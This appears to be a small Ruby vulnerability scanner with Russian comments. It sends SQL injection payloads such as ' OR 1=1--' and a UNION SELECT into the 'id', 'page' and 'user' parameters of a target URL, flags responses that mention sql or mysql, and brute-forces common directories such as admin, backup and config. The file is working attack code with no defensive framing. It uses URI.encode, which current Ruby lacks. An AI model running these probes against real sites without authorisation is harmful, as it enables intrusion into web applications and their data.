require 'net/http'
require 'uri'
require 'thread'

target = ARGV[0] || 'http://localhost:8000'

# SQL инъекции
payloads = ["'", "\"", " OR 1=1--", " UNION SELECT 1,2,3--"]
params = ['id', 'page', 'user']

payloads.each do |p|
    params.each do |param|
        uri = URI("#{target}?#{param}=#{URI.encode(p)}")
        res = Net::HTTP.get_response(uri)
        if res.body.include?('sql') || res.body.include?('mysql')
            puts "[!] SQLi: #{uri}"
        end
    end
end

# Брутфорс директорий
dirs = ['admin', 'backup', 'config', 'uploads']
dirs.each do |d|
    uri = URI("#{target}/#{d}")
    res = Net::HTTP.get_response(uri)
    if res.code == '200'
        puts "[!] Dir: #{uri}"
    end
end